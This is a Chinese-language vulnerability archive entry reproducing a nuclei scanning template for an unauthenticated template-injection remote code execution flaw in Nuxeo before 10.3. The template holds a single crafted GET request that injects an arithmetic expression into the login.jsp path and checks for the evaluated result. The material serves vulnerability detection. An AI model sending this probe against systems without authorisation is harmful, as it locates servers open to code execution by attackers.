---
title: 'nuxeo-ssti-rce: Nuxeo <10.3 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: nuxeo
product: Nuxeo
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nuxeo-ssti-rce.yaml
biupoc_url: https://poc.biu.life/ti/I82uK35ipWTBgX_AmlMvxcyowQZBC42ONSMewwAjVXNa_GGbWs_LGX7sL5YjlmRCg7wfir8Vr_30Im42VP_9H_MgnpFX6Qo3
references:
- https://nuxeo.com/
- https://www.nuxeo.com/
---

# nuxeo-ssti-rce: Nuxeo <10.3 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/I82uK35ipWTBgX_AmlMvxcyowQZBC42ONSMewwAjVXNa_GGbWs_LGX7sL5YjlmRCg7wfir8Vr_30Im42VP_9H_MgnpFX6Qo3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nuxeo
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

Nuxeo prior to version 10.3 is susceptible to an unauthenticated remote code execution vulnerability via server-side template injection.

## PoC

```yaml
id: nuxeo-ssti-rce

info:
  name: Nuxeo <10.3 - Remote Code Execution
  author: madrobot
  severity: high
  description: |
    Nuxeo prior to version 10.3 is susceptible to an unauthenticated remote code execution vulnerability via server-side template injection.
  impact: |
    Successful exploitation of this vulnerability could allow an attacker to execute arbitrary code on the affected system.
  remediation: |
    Upgrade Nuxeo to version 10.3 or later to mitigate this vulnerability.
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2018-16299
  metadata:
    max-request: 1
  tags: nuxeo,ssti,rce,bypass,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/nuxeo/login.jsp/pwn${31333333330+7}.xhtml"

    matchers:
      - type: word
        part: body
        words:
          - "31333333337"
# digest: 490a004630440220447549db467e6a78247b5c1647ee2ddc4a2f90367b522b18eaa4d2a42df253d0022066c11213954aa981e071bbfd86b5603ead438a22d5b9136f7536d901ba0fba36:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_nuxeo-ssti-rce-nuxeo-10-3-remote-code-execution.yaml`](../../pocs/2026/2026_nuxeo-ssti-rce-nuxeo-10-3-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nuxeo-ssti-rce.yaml
- https://nuxeo.com/
- https://www.nuxeo.com/
